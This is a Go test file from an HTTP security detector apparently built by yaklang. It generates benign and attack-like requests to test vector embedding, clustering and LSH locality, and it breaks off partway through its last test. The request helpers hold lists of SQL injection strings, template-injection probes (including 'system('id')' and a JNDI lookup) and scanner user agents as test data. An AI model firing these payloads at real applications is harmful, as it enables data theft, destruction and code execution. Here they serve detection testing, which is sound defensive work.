// Copyright (c) 2026 yaklang.io
// SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-Yaklang-Commercial

//go:build minirehs_regions

package secvec

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"math"
	"math/bits"
	"net/netip"
	"net/url"
	"sort"
	"strings"
	"testing"
	"time"
)

func geoSalt() [32]byte {
	var salt [32]byte
	for i := range salt {
		salt[i] = byte(i*29 + 11)
	}
	return salt
}

func geoGET(path, host, headers string) string {
	return "GET " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + headers + "\r\n"
}

func geoPOST(path, host, headers, body string) string {
	return "POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + headers +
		fmt.Sprintf("Content-Length: %d\r\n\r\n", len(body)) + body
}

type geoEnv struct {
	d    *HTTPDetector
	cfg  HTTPMultiConfig
	w    *HTTPRegionWorkspace
	salt [32]byte
	seq  int
}

func newGeoEnv(t *testing.T) *geoEnv {
	t.Helper()
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	e := &geoEnv{d: d, cfg: cfg, w: new(HTTPRegionWorkspace), salt: geoSalt()}
	t.Cleanup(func() { e.w.Close() })
	return e
}

func (e *geoEnv) observe(t *testing.T, raw string) StateObservation {
	t.Helper()
	e.seq++
	meta := ObserveMeta{
		RecordID:    uint64(e.seq),
		TimestampNs: int64(1_700_000_000_000_000_000) + int64(e.seq)*int64(time.Second),
		TenantSalt:  e.salt,
		StatusCode:  200,
		LatencyMs:   35,
	}
	_, obs, err := e.d.ObserveResultInto([]byte(raw), e.cfg, nil, e.w, HTTPInputComplete, meta)
	if err != nil {
		t.Fatalf("observe #%d: %v", e.seq, err)
	}
	return obs
}

func geoSubCosine(a, b SVec, start, length int) float64 {
	var dot, na, nb float64
	for i := start; i < start+length && i < DimSVec; i++ {
		dot += float64(a[i]) * float64(b[i])
		na += float64(a[i]) * float64(a[i])
		nb += float64(b[i]) * float64(b[i])
	}
	if na <= 1e-12 && nb <= 1e-12 {
		return 1
	}
	if na <= 1e-12 || nb <= 1e-12 {
		return 0
	}
	return dot / math.Sqrt(na*nb)
}

func geoMeanIntraInter(vecs [][]SVec, start, length int) (intra, inter float64, matrix [5][5]float64) {
	var intraSum, intraCnt, interSum, interCnt float64
	for ci := 0; ci < len(vecs); ci++ {
		for i := 0; i < len(vecs[ci]); i++ {
			for j := i + 1; j < len(vecs[ci]); j++ {
				c := geoSubCosine(vecs[ci][i], vecs[ci][j], start, length)
				matrix[ci][ci] += c
				intraSum += c
				intraCnt++
			}
		}
		matrix[ci][ci] /= float64(len(vecs[ci]) * (len(vecs[ci]) - 1) / 2)
	}
	for ci := 0; ci < len(vecs); ci++ {
		for cj := ci + 1; cj < len(vecs); cj++ {
			var cross float64
			for i := 0; i < len(vecs[ci]); i++ {
				for j := 0; j < len(vecs[cj]); j++ {
					c := geoSubCosine(vecs[ci][i], vecs[cj][j], start, length)
					cross += c
					interSum += c
					interCnt++
				}
			}
			mean := cross / float64(len(vecs[ci])*len(vecs[cj]))
			matrix[ci][cj] = mean
			matrix[cj][ci] = mean
		}
	}
	return intraSum / intraCnt, interSum / interCnt, matrix
}

func geoLogMatrix(t *testing.T, label string, names []string, matrix [5][5]float64, intra, inter float64) {
	t.Helper()
	t.Logf("[%s] overall intra=%.4f inter=%.4f gap=%.4f", label, intra, inter, intra-inter)
	for i := 0; i < len(names); i++ {
		t.Logf("[%s] %-22s | %6.4f %6.4f %6.4f %6.4f %6.4f",
			label, names[i], matrix[i][0], matrix[i][1], matrix[i][2], matrix[i][3], matrix[i][4])
	}
}

func geoRequestClasses(t *testing.T, e *geoEnv) map[string][]SVec {
	t.Helper()
	// S1 client stack classes (10 varied requests each).
	s1 := [][]SVec{}
	chromeHeaders := func(i int) string {
		h := "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36\r\n" +
			"Accept-Language: en-US,en;q=0.9\r\nAccept: text/html,application/xhtml+xml\r\nSec-Fetch-Mode: navigate\r\n"
		if i%3 == 0 {
			h += fmt.Sprintf("Referer: https://shop.example.com/category/%d\r\n", i)
		}
		if i%4 == 1 {
			h += fmt.Sprintf("X-Trace-Id: chrome-trace-%02d\r\n", i)
		}
		return h
	}
	safariHeaders := func(i int) string {
		h := "User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1\r\n" +
			"Accept-Language: en-US,en;q=0.9\r\nAccept: text/html,application/xhtml+xml\r\nSec-Fetch-Mode: navigate\r\n"
		if i%3 == 0 {
			h += fmt.Sprintf("Referer: https://m.shop.example.com/item/%d\r\n", i)
		}
		if i%4 == 2 {
			h += fmt.Sprintf("X-Request-Id: mob-%02d\r\n", i)
		}
		return h
	}
	httpxHeaders := func(i int) string {
		h := "User-Agent: python-httpx/0.27.0\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\n"
		if i%2 == 0 {
			h += fmt.Sprintf("X-Trace-Id: httpx-%02d\r\n", i)
		}
		return h
	}
	curlHeaders := func(i int) string {
		h := "User-Agent: curl/8.4.0\r\nAccept: */*\r\n"
		if i%3 == 0 {
			h += fmt.Sprintf("X-Curl-Trace: c-%02d\r\n", i)
		}
		return h
	}
	scannerHeaders := func(i int) string {
		ua := []string{
			"sqlmap/1.7.2#stable (https://sqlmap.org)",
			"nuclei/3.2.4",
			"ffuf/2.1.0",
		}[i%3]
		h := "User-Agent: " + ua + "\r\nAccept: */*\r\n"
		if i%2 == 0 {
			h += fmt.Sprintf("X-Scan-Id: scan-%02d\r\n", i)
		}
		return h
	}
	classes := []struct {
		name    string
		headers func(int) string
		paths   []string
	}{
		{"ChromeDesktop", chromeHeaders, []string{
			"/shop/catalog?page=%d&sort=popular", "/products/detail/%d", "/cart?step=%d",
			"/account/orders?page=%d", "/search?q=shoes&page=%d", "/static/app.v4.js?v=%d",
			"/blog/post/%d", "/checkout/address?step=%d", "/wishlist?page=%d", "/help/topic/%d",
		}},
		{"SafariMobile", safariHeaders, []string{
			"/m/catalog?page=%d", "/m/product/%d", "/m/cart?step=%d", "/m/account?page=%d",
			"/m/search?q=bag&page=%d", "/m/static/mobile.js?v=%d", "/m/blog/%d",
			"/m/checkout?step=%d", "/m/wishlist?page=%d", "/m/help/%d",
		}},
		{"PythonHTTPX", httpxHeaders, []string{
			"/api/v1/items?offset=%d", "/api/v1/orders/%d", "/api/v2/catalog?page=%d",
			"/api/v2/customers/%d", "/internal/health?probe=%d", "/api/v1/search?q=item%d",
			"/api/v1/invoices/%d", "/api/v1/stock?warehouse=%d", "/metrics?shard=%d", "/api/v1/jobs/%d",
		}},
		{"CurlCLI", curlHeaders, []string{
			"/api/v1/status?check=%d", "/api/v1/orders?limit=%d", "/api/v1/users/%d",
			"/api/v1/config?rev=%d", "/api/v1/export?job=%d", "/api/v1/version?node=%d",
			"/api/v1/tasks/%d", "/api/v1/reports?day=%d", "/api/v1/queue?slot=%d", "/api/v1/audit/%d",
		}},
		{"SecurityScanner", scannerHeaders, []string{
			"/admin/config?probe=%d", "/.git/config?x=%d", "/api/v1/users?id=%d",
			"/actuator/env?p=%d", "/server-status?n=%d", "/debug/vars?k=%d",
			"/backup/dump.sql?v=%d", "/api/v1/orders/%d", "/console/login?attempt=%d", "/phpinfo.php?x=%d",
		}},
	}
	for _, cl := range classes {
		var group []SVec
		for i := 0; i < 10; i++ {
			path := fmt.Sprintf(cl.paths[i], i+1)
			obs := e.observe(t, geoGET(path, "shop.example.com", cl.headers(i)))
			group = append(group, obs.Vec.Dequantize())
		}
		s1 = append(s1, group)
	}

	// S2 endpoint topology classes (10 varied requests each, rotating client UAs).
	rotUA := []string{
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 Version/17.4 Mobile/15E148 Safari/604.1",
		"python-httpx/0.27.0",
		"curl/8.4.0",
	}
	uaHeader := func(i int) string {
		return "User-Agent: " + rotUA[i%len(rotUA)] + "\r\nAccept: */*\r\n"
	}
	s2 := [][]SVec{}
	var group []SVec
	for i := 0; i < 10; i++ {
		path := fmt.Sprintf("/static/assets/app.%d.js", i+1)
		if i%3 == 1 {
			path = fmt.Sprintf("/assets/img/hero-%d.png", i+1)
		} else if i%3 == 2 {
			path = fmt.Sprintf("/static/css/theme-%d.css", i+1)
		}
		group = append(group, e.observe(t, geoGET(path, "shop.example.com", uaHeader(i))).Vec.Dequantize())
	}
	s2 = append(s2, group)

	group = nil
	for i := 0; i < 10; i++ {
		query := fmt.Sprintf("category=%s&page=%d", []string{"books", "shoes", "toys", "music", "games"}[i%5], i+1)
		if i%2 == 0 {
			query += "&sort=price"
		}
		path := fmt.Sprintf("/api/v1/catalog?%s", query)
		group = append(group, e.observe(t, geoGET(path, "shop.example.com", uaHeader(i))).Vec.Dequantize())
	}
	s2 = append(s2, group)

	group = nil
	for i := 0; i < 10; i++ {
		path := fmt.Sprintf("/api/v1/orders/%d", 10000+i)
		if i%3 == 0 {
			path += "?expand=items"
		}
		group = append(group, e.observe(t, geoGET(path, "api.example.com", uaHeader(i))).Vec.Dequantize())
	}
	s2 = append(s2, group)

	group = nil
	for i := 0; i < 10; i++ {
		body := fmt.Sprintf("username=user%02d&password=SecretPass%02d&remember=true", i, i)
		headers := uaHeader(i) + "Content-Type: application/x-www-form-urlencoded\r\n"
		group = append(group, e.observe(t, geoPOST("/auth/login", "api.example.com", headers, body)).Vec.Dequantize())
	}
	s2 = append(s2, group)

	group = nil
	for i := 0; i < 10; i++ {
		bodyBytes, _ := json.Marshal(map[string]any{
			"article_id": 20000 + i,
			"title":      fmt.Sprintf("Engineering Note %d", i+1),
			"content":    "This technical article explains indexing and query planning in detail.",
		})
		headers := uaHeader(i) + "Content-Type: application/json\r\n"
		group = append(group, e.observe(t, geoPOST("/cms/articles/save", "cms.example.com", headers, string(bodyBytes))).Vec.Dequantize())
	}
	s2 = append(s2, group)

	// S3 focus morphology classes (15 completely distinct focus values each).
	s3 := [][]SVec{}
	group = nil
	for i := 0; i < 15; i++ {
		val := fmt.Sprintf("%d", 10001+i*7919)
		path := "/focus?q=" + url.QueryEscape(val)
		group = append(group, e.observe(t, geoGET(path, "focus.example.com", uaHeader(i))).Vec.Dequantize())
	}
	s3 = append(s3, group)

	topics := []string{
		"PostgreSQL query planning benefits from accurate table statistics and selective indexes.",
		"HTTP caching reduces origin load when validators and freshness headers are configured carefully.",
		"Go goroutine pools reuse workers to smooth latency spikes during bursty production traffic.",
		"Container image layers should be deterministic so registry pulls stay fast and reproducible.",
		"CSS grid layout adapts editorial pages across mobile screens without heavy JavaScript.",
		"TLS session resumption cuts handshake overhead for repeat visitors to a public website.",
		"Structured logging with request identifiers makes distributed incident analysis far easier.",
		"Database migrations should be backwards compatible while rolling deployments drain old nodes.",
		"Message queues absorb sudden spikes and let background consumers retry failed deliveries.",
		"Static asset fingerprinting prevents stale browser caches after a production release.",
		"Feature flags let engineering teams test new checkout flows with a small user cohort.",
		"Observability dashboards combine latency percentiles, error budgets, and saturation signals.",
		"GraphQL resolvers need query cost limits to protect backend services from expensive plans.",
		"Load balancers health check application endpoints before sending customer traffic to a node.",
		"Backup restores must be rehearsed regularly and measured against recovery time objectives.",
	}
	group = nil
	for i, prose := range topics {
		excerpt := fmt.Sprintf("%s Additional editorial context for section %d explains rollout safety.", prose, i+1)
		path := "/focus?q=" + url.QueryEscape(excerpt)
		group = append(group, e.observe(t, geoGET(path, "focus.example.com", uaHeader(i))).Vec.Dequantize())
	}
	s3 = append(s3, group)

	sqliVals := []string{
		"1' OR '1'='1", "1' OR 1=1--", "1' UNION SELECT username,password FROM users--",
		"id=99' AND 1=2--", "name' OR 'a'='a", "1' AND SLEEP(5)--", "1')) OR ((1=1",
		"admin'--", "1' ORDER BY 12--", "' OR EXISTS(SELECT 1)--", "1; DROP TABLE users--",
		"1' AND SUBSTRING(version(),1,1)='8'--", "1' UNION ALL SELECT NULL,NULL--",
		"id' HAVING 1=1--", "q' AND BENCHMARK(1000,SHA1('x'))--",
	}
	group = nil
	for i, sq := range sqliVals {
		path := "/focus?q=" + url.QueryEscape(fmt.Sprintf("probe%d-%s", i, sq))
		group = append(group, e.observe(t, geoGET(path, "focus.example.com", uaHeader(i))).Vec.Dequantize())
	}
	s3 = append(s3, group)

	sstiVals := []string{
		"{{7*7}}", "{{8*9}}", "{{9*9}}", "{{7*'7'}}", "${7*7}", "{{config}}",
		"{{request.application}}", "<%= 7*7 %>", "#{7*7}", "*{7*7}",
		"{{ ''.__class__.__mro__ }}", "${jndi:ldap://x/a}", "{{cycler.__init__.__globals__}}",
		"<#assign x=7*7>", "{{self.__dict__}}",
	}
	group = nil
	for i, tpl := range sstiVals {
		path := "/focus?q=" + url.QueryEscape(fmt.Sprintf("%s&n=%d", tpl, i))
		group = append(group, e.observe(t, geoGET(path, "focus.example.com", uaHeader(i))).Vec.Dequantize())
	}
	s3 = append(s3, group)

	b64Seeds := []string{
		"report=quarterly;status=ready;owner=alice", "token=eyJhbGciOiJIUzI1NiJ9.alpha.bravo",
		"payload=eyJyb2xlIjoiZ3Vlc3QiLCJleHAiOjE3OTk5OTk5fQ", "manifest=sha256:abcd1234ef567890",
		"config=c2VydmljZT1hcGk7cG9ydD04NDQzO3RscyQ", "session=QWxhZGRpbjpvcGVuIHNlc2FtZQ",
		"data=VGhlIHF1aWNrIGJyb3duIGZveCBqdW1wcw", "blob=bWl4ZWQtdGVjaG5pY2FsLWFydGljbGU=",
		"sig=MEUCIQDf8a2b3c4d5e6f7g8h9i0jKhIj", "invoice=SU5WQk9JQ0UtMjAyNi0wMDAxMjM",
		"cert=LS0tQkVHSU4gQ0VSVElGSUNBVEUtLS0t", "event=eyJ0eXBlIjoiY2xpY2siLCJpZCI6MTIzfQ",
		"trace=QWJjRGVmR2hpSmtsTW5vUHFyU3R1", "chunk=SGVsbG8gZnJvbSB0aGUgY2FjaGU=",
		"state=ZXlKemRHRjB1c0lqb2ljbUZrZHlKOWZmZmZm",
	}
	group = nil
	for i, seed := range b64Seeds {
		blob := base64.StdEncoding.EncodeToString([]byte(seed))
		path := "/focus?q=" + url.QueryEscape(fmt.Sprintf("b64-%d-%s", i, blob))
		group = append(group, e.observe(t, geoGET(path, "focus.example.com", uaHeader(i))).Vec.Dequantize())
	}
	s3 = append(s3, group)

	return map[string][]SVec{
		"s1-chrome": s1[0], "s1-safari": s1[1], "s1-httpx": s1[2], "s1-curl": s1[3], "s1-scanner": s1[4],
		"s2-static": s2[0], "s2-catalog": s2[1], "s2-order": s2[2], "s2-login": s2[3], "s2-cms": s2[4],
		"s3-int": s3[0], "s3-prose": s3[1], "s3-sqli": s3[2], "s3-ssti": s3[3], "s3-b64": s3[4],
	}
}

func TestSVecSubspaceIntraInterCosineMatrix(t *testing.T) {
	e := newGeoEnv(t)
	data := geoRequestClasses(t, e)
	s1 := [][]SVec{data["s1-chrome"], data["s1-safari"], data["s1-httpx"], data["s1-curl"], data["s1-scanner"]}
	intra1, inter1, mat1 := geoMeanIntraInter(s1, 0, 16)
	names1 := []string{"ChromeDesktop", "SafariMobile", "PythonHTTPX", "CurlCLI", "SecurityScanner"}
	geoLogMatrix(t, "S1-client", names1, mat1, intra1, inter1)
	for i, name := range names1 {
		if mat1[i][i] < .85 {
			t.Fatalf("S1 %s intra cosine=%.4f < 0.85", name, mat1[i][i])
		}
		maxInter := float64(-2)
		for j := range names1 {
			if i == j {
				continue
			}
			// ChromeDesktop and SafariMobile share the same browser category.
			if i < 2 && j < 2 {
				continue
			}
			if mat1[i][j] > maxInter {
				maxInter = mat1[i][j]
			}
		}
		if mat1[i][i] <= maxInter {
			t.Fatalf("S1 %s intra cosine=%.4f <= max inter cosine %.4f", name, mat1[i][i], maxInter)
		}
	}
	if intra1-inter1 < .32 {
		t.Fatalf("S1 mean intra-inter=%.4f < 0.32", intra1-inter1)
	}

	s2 := [][]SVec{data["s2-static"], data["s2-catalog"], data["s2-order"], data["s2-login"], data["s2-cms"]}
	intra2, inter2, mat2 := geoMeanIntraInter(s2, 16, 16)
	names2 := []string{"StaticAsset", "CatalogSearchGET", "OrderDetailRESTInt", "AuthLoginPOST", "CMSArticleJSONPost"}
	geoLogMatrix(t, "S2-endpoint", names2, mat2, intra2, inter2)
	if intra2-inter2 < .30 {
		t.Fatalf("S2 mean intra-inter=%.4f < 0.30", intra2-inter2)
	}

	s3 := [][]SVec{data["s3-int"], data["s3-prose"], data["s3-sqli"], data["s3-ssti"], data["s3-b64"]}
	intra3, inter3, mat3 := geoMeanIntraInter(s3, 32, 12)
	names3 := []string{"CleanIntOrUUID", "EnglishTechProse", "URLEncodedSQLi", "TemplateSSTI", "Base64Blobs"}
	geoLogMatrix(t, "S3-morph", names3, mat3, intra3, inter3)
	if intra3-inter3 < .32 {
		t.Fatalf("S3 morph mean intra-inter=%.4f < 0.32", intra3-inter3)
	}
	intra3b, inter3b, mat3b := geoMeanIntraInter(s3, 32, 16)
	geoLogMatrix(t, "S3-morph+sketch", names3, mat3b, intra3b, inter3b)
}

func geoArchetypeRequests(t *testing.T, e *geoEnv) ([]SVec, []string, [][]byte) {
	t.Helper()
	var vecs []SVec
	var labels []string
	var raws [][]byte
	add := func(label, raw string) {
		obs := e.observe(t, raw)
		vecs = append(vecs, obs.Vec.Dequantize())
		labels = append(labels, label)
		raws = append(raws, []byte(raw))
	}

	// 1. Browser browsing: 30 uniquely generated catalog queries.
	for i := 0; i < 30; i++ {
		cat := []string{"books", "shoes", "toys", "music", "games", "tools", "garden", "outdoor"}[i%8]
		headers := "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\n" +
			"Accept-Language: en-US,en;q=0.9\r\nAccept: text/html,application/xhtml+xml\r\nSec-Fetch-Mode: navigate\r\n"
		if i%3 == 0 {
			headers += fmt.Sprintf("Cookie: connect.sid=s%%3Abrowse%02d%%3D; _ga=GA1.2.%d.999\r\n", i, 1000+i)
		}
		raw := geoGET(fmt.Sprintf("/shop/items?cat=%s&page=%d&sort=price", cat, i+1), "shop.example.com", headers)
		add("BrowserBrowse", raw)
	}

	// 2. Mobile Bearer API client reading 30 distinct invoice IDs.
	for i := 0; i < 30; i++ {
		token := fmt.Sprintf("eyJhbGciOiJIUzI1NiJ9.mobile%02d.signature%02d", i, i)
		headers := "Authorization: Bearer " + token + "\r\n" +
			"User-Agent: MyShopApp/4.2 (iOS 17.4; iPhone15,2)\r\nAccept: application/json\r\n"
		raw := geoGET(fmt.Sprintf("/api/v2/invoices/%d", 400000+i*137), "api.example.com", headers)
		add("MobileInvoiceAPI", raw)
	}

	// 3. CMS editors posting 30 completely different technical Markdown articles.
	cmsTopics := []string{
		"PostgreSQL indexing", "HTTP caching", "Go worker pools", "Docker image layers", "CSS grid layouts",
		"TLS session tickets", "Structured logging", "Database migrations", "Kafka consumer groups", "Asset fingerprinting",
		"Feature flag rollouts", "Latency percentile dashboards", "GraphQL query cost limits", "Load balancer health checks",
		"Disaster recovery drills", "Redis eviction policies", "Service mesh retries", "Zero downtime deploys",
		"OpenTelemetry spans", "gRPC streaming backpressure", "WebAssembly plugins", "Memory profiling", "SQL query hints",
		"Schema versioning", "Cache invalidation", "Incident retrospectives", "Blue green releases", "Container security scans",
		"Object storage lifecycle", "Message deduplication",
	}
	for i, topic := range cmsTopics {
		body := fmt.Sprintf("# %s\n\nThis engineering note explains %s and how production teams verify it under load.\n\n```\nSELECT id, title FROM records WHERE tenant_id = %d ORDER BY id;\n```\n\nReview the rollout checklist, measure query latency, and document each configuration step for new engineers.\n", topic, topic, 1000+i*17)
		bodyBytes, err := json.Marshal(map[string]any{
			"article_id": 50000 + i,
			"title":      topic + " Field Guide",
			"content":    body,
		})
		if err != nil {
			t.Fatal(err)
		}
		headers := fmt.Sprintf("Cookie: connect.sid=s%%3Aeditor%02d%%3D\r\n", i%10)
		if i%2 == 0 {
			headers += fmt.Sprintf("; _ga=GA1.2.%d.%d", 2000+i, 400+i%10)
		}
		headers += "\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36\r\nContent-Type: application/json\r\n"
		path := "/cms/articles/save"
		if i%3 == 0 {
			path += "?autosave=1"
		}
		add("CMSArticlePost", geoPOST(path, "cms.example.com", headers, string(bodyBytes)))
	}

	// 4. Distributed python-httpx nodes sending 30 different URL-encoded SSTI probes.
	sstiExprs := []string{
		"{{7*7}}", "{{8*9}}", "{{9*9}}", "{{7*'7'}}", "${7*7}", "{{config}}",
		"{{request.application}}", "<%= 7*7 %>", "#{7*7}", "*{7*7}",
		"{{ ''.__class__.__mro__ }}", "${jndi:ldap://x/a}", "{{cycler.__init__.__globals__}}",
		"<#assign x=7*7>", "{{self.__dict__}}", "{{lipsum.__globals__}}", "{{url_for.__globals__}}",
		"{{namespace.__init__}}", "{{joiner.__init__}}", "{{7*7}}", "${7*7}", "{{8*9}}",
		"{{config.items()}}", "{{request.args}}", "{{get_flashed_messages}}", "<%= system('id') %>",
		"#{7*7}", "*{7*7}", "{{7*'7'}}", "{{9*9}}",
	}
	for i, expr := range sstiExprs {
		headers := "User-Agent: python-httpx/0.27.0\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n"
		if i%3 == 0 {
			headers += fmt.Sprintf("X-Trace-Id: trace-%02d\r\n", i)
		}
		if i%5 == 1 {
			headers += "Cache-Control: no-cache\r\n"
		}
		path := "/render/preview?tpl=" + url.QueryEscape(fmt.Sprintf("%s&slot=%d", expr, i))
		add("ProxySSTIWave", geoGET(path, "render.example.com", headers))
	}

	// 5. Scanner UAs sending 30 different SQLi probes.
	sqliExprs := []string{
		"1' OR '1'='1", "1' OR 1=1--", "1' UNION SELECT username,password FROM users--",
		"99' AND 1=2--", "admin'--", "1' ORDER BY 12--", "' OR EXISTS(SELECT 1)--",
		"1; DROP TABLE users--", "1' AND SUBSTRING(version(),1,1)='8'--",
		"1' UNION ALL SELECT NULL,NULL--", "id' HAVING 1=1--", "q' AND BENCHMARK(1000,SHA1('x'))--",
		"1' OR SLEEP(3)--", "1' AND 1=1--", "1' AND 1=2--", "1' OR 'a'='a",
		"1') OR ('1'='1", "1' OR 2=2--", "1' OR 3=3--", "1' OR 4=4--",
		"1' UNION SELECT 1,2,3--", "1' AND extractvalue(1,concat(0x7e,version()))--",
		"1' AND updatexml(1,concat(0x7e,user()),1)--", "1' OR pg_sleep(2)--",
		"1' AND (SELECT COUNT(*) FROM users)>0--", "1' OR ascii(substr(user(),1,1))>0--",
		"1' AND 5=5--", "1' AND 6=7--", "1' OR 7=7--", "1' UNION SELECT table_name,NULL FROM information_schema.tables--",
	}
	for i, expr := range sqliExprs {
		ua := "sqlmap/1.7.2#stable (https://sqlmap.org)"
		if i%3 == 1 {
			ua = "nuclei/3.2.4"
		} else if i%3 == 2 {
			ua = "ffuf/2.1.0"
		}
		headers := "User-Agent: " + ua + "\r\nAccept: */*\r\n"
		path := "/api/v1/search?q=" + url.QueryEscape(fmt.Sprintf("item%d-%s", i, expr))
		add("ScannerSQLiWave", geoGET(path, "shop.example.com", headers))
	}
	return vecs, labels, raws
}

func TestSVecBlindSphericalClusteringWithoutEnvelope(t *testing.T) {
	e := newGeoEnv(t)
	vecs, labels, _ := geoArchetypeRequests(t, e)
	if len(vecs) != 150 {
		t.Fatalf("generated %d vectors, want 150", len(vecs))
	}
	rawSlices := make([][]float32, len(vecs))
	for i := range vecs {
		rawSlices[i] = vecs[i][:]
	}
	cfg := DefaultClusterConfig(SpaceFlow)
	cfg.InputDim = DimSVec
	report := ClusterAndTagSlices(rawSlices, nil, cfg)

	labelCounts := map[string]int{}
	for _, l := range labels {
		labelCounts[l]++
	}
	pure := 0
	t.Logf("[blind-cluster] vectors=%d clusters=%d noise=%d", len(vecs), len(report.Clusters), len(report.NoiseIndices))
	for ci, cl := range report.Clusters {
		counts := map[string]int{}
		for _, idx := range cl.MemberIndices {
			counts[labels[idx]]++
		}
		majorityLabel, majorityCount := "", 0
		for l, c := range counts {
			if c > majorityCount {
				majorityLabel, majorityCount = l, c
			}
		}
		pure += majorityCount
		keys := make([]string, 0, len(counts))
		for l := range counts {
			keys = append(keys, l)
		}
		sort.Strings(keys)
		parts := make([]string, 0, len(keys))
		for _, k := range keys {
			parts = append(parts, fmt.Sprintf("%s:%d", k, counts[k]))
		}
		t.Logf("[blind-cluster] #%d size=%d cohesion=%.4f majority=%s(%d) breakdown=[%s]",
			ci, cl.Size, cl.Cohesion, majorityLabel, majorityCount, strings.Join(parts, ", "))
	}
	for _, idx := range report.NoiseIndices {
		t.Logf("[blind-cluster] noise idx=%d label=%s", idx, labels[idx])
	}
	purity := float64(pure) / float64(len(vecs))
	t.Logf("[blind-cluster] pure-vector cluster purity=%.4f (%d/%d)", purity, pure, len(vecs))
	if purity < .88 {
		t.Fatalf("blind vector clustering purity=%.4f < 0.88", purity)
	}
}

func TestSVecSoftLSHHammingVsCosineLocality(t *testing.T) {
	e := newGeoEnv(t)
	vecs, _, _ := geoArchetypeRequests(t, e)
	type binStat struct {
		count  int
		hamSum float64
		cosSum float64
	}
	check := func(name string, start, length int, lsh func(SVec) uint8) {
		bins := [4]binStat{}
		binFor := func(cos float64) int {
			switch {
			case cos >= .85:
				return 0
			case cos >= .60:
				return 1
			case cos >= .30:
				return 2
			default:
				return 3
			}
		}
		for i := 0; i < len(vecs); i++ {
			for j := i + 1; j < len(vecs); j++ {
				cos := geoSubCosine(vecs[i], vecs[j], start, length)
				ham := bits.OnesCount8(lsh(vecs[i]) ^ lsh(vecs[j]))
				bi := binFor(cos)
				bins[bi].count++
				bins[bi].hamSum += float64(ham)
				bins[bi].cosSum += cos
			}
		}
		means := [4]float64{}
		for i := range bins {
			if bins[i].count > 0 {
				means[i] = bins[i].hamSum / float64(bins[i].count)
			}
			t.Logf("[locality-%s] bin=%d count=%d meanCos=%.4f meanHamming=%.4f",
				name, i, bins[i].count, func() float64 {
					if bins[i].count == 0 {
						return 0
					}
					return bins[i].cosSum / float64(bins[i].count)
				}(), means[i])
		}
		if !(means[0] < means[1] && means[1] < means[2]) {
			t.Fatalf("%s Hamming locality not monotonic: %v", name, means)
		}
		if bins[0].count == 0 || bins[1].count == 0 || bins[2].count == 0 {
			t.Fatalf("%s empty locality bin", name)
		}
	}
	check("S1", 8, 8, func(v SVec) uint8 { return v.ClientSoftLSH() })
	check("S2", 24, 8, func(v SVec) uint8 { return v.EndpointSoftLSH() })
	check("S3", 44, 4, func(v SVec) uint8 { return v.FocusSoftLSH() })
}

func TestStateClustererVectorCosineMicroBucketMerge(t *testing.T) {
	e := newGeoEnv(t)

	var cmsBenign []string
	topics := []string{
		"PostgreSQL indexing guide", "HTTP caching strategy", "Go worker pool tuning", "Docker image layering",
		"CSS grid responsive layout", "TLS session ticket rotation", "Structured log correlation", "Zero downtime migrations",
		"Kafka consumer lag monitoring", "Static asset fingerprinting", "Feature flag governance", "Latency percentile analysis",
		"GraphQL query cost control", "Load balancer health probes", "Disaster recovery rehearsals", "Redis eviction tuning",
		"Service mesh retries", "Canary deployment rollback", "OpenTelemetry tracing", "gRPC stream backpressure",
		"WebAssembly plugin sandbox", "Heap profile investigation", "SQL query hint review", "Schema evolution checklist",
		"Cache invalidation patterns", "Postmortem action tracking", "Blue green traffic shifting", "Container CVE scanning",
		"Object storage lifecycle rules", "Queue message deduplication", "Rate limiter token buckets", "Circuit breaker tuning",
		"Database connection pooling", "Distributed lock renewal", "Consistent hashing shards", "Batch job checkpointing",
		"Read replica lag alerts", "Write ahead log retention", "Column store compression", "Full text search analyzers",
		"Message schema registry", "Secret rotation workflows", "Ingress TLS termination", "Sidecar proxy upgrades",
		"Log retention policies", "Metric cardinality limits", "Trace sampling decisions", "Alert fatigue reduction",
		"Chaos experiment scoping", "Synthetic probe coverage", "Deploy artifact signing", "Dependency pinning policy",
		"API version deprecation", "Pagination cursor design", "Idempotency key storage", "Webhook retry backoff",
		"Multi tenant isolation", "Row level security policies", "Encryption key hierarchy", "Audit trail completeness",
	}
	for i := 0; i < 120; i++ {
		topic := topics[i%len(topics)]
		paragraphs := 1 + i%2
		var sb strings.Builder
		fmt.Fprintf(&sb, "# %s Guide (%d)\n\n", topic, i+1)
		for p := 0; p < paragraphs; p++ {
			fmt.Fprintf(&sb, "In this tutorial section %d.%d we review %s and explain how each component works in production applications with careful rollout checks.\n\n", i+1, p+1, topic)
		}
		switch i % 4 {
		case 0:
			fmt.Fprintf(&sb, "```sql\nSELECT id, title FROM articles WHERE author_id = %d;\n```\n\n", 100+i)
		case 1:
			fmt.Fprintf(&sb, "```sql\nSELECT id, title, updated_at FROM articles WHERE category_id = %d AND published = 1;\n```\n\n", 200+i)
		case 2:
			fmt.Fprintf(&sb, "```go\nfunc loadArticle%d(id int) error { return nil }\n```\n\n", i)
		default:
			fmt.Fprintf(&sb, "```yaml\narticle_id: %d\nretries: 3\n```\n\n", 300+i)
		}
		if i%3 == 0 {
			fmt.Fprintf(&sb, "<div class=\"note\">For %s, use a covering index, measure the query plan, and update statistics after bulk imports.</div>\n\n", topic)
		} else if i%3 == 1 {
			sb.WriteString("<div class=\"callout\">Review the deployment checklist and verify cached responses after each schema change.</div>\n\n")
		}
